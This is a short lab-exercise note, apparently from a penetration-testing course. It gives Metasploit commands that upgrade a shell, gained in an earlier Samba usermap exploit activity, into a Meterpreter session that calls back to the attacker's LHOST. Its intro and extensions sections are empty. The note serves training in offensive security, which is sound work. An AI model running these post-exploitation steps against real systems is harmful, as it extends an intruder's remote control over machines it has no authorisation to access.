# Meterpreter shell upgrade

## Pre requisites
[Samba usermap remote command execution](samba-usermap-remote-command-ex)

## Intro

## Activity

    search shell_to_meterpreter
    use post/multi/manage/shell_to_meterpreter

    options
    set LHOST YOUR_IP_ADDRESS
    sessions
    set SESSION (Whichever session you started in the previous activity, the one with shell cmd/unix) 
    exploit
    sessions

you should see a new meterpreter session



## Extensions
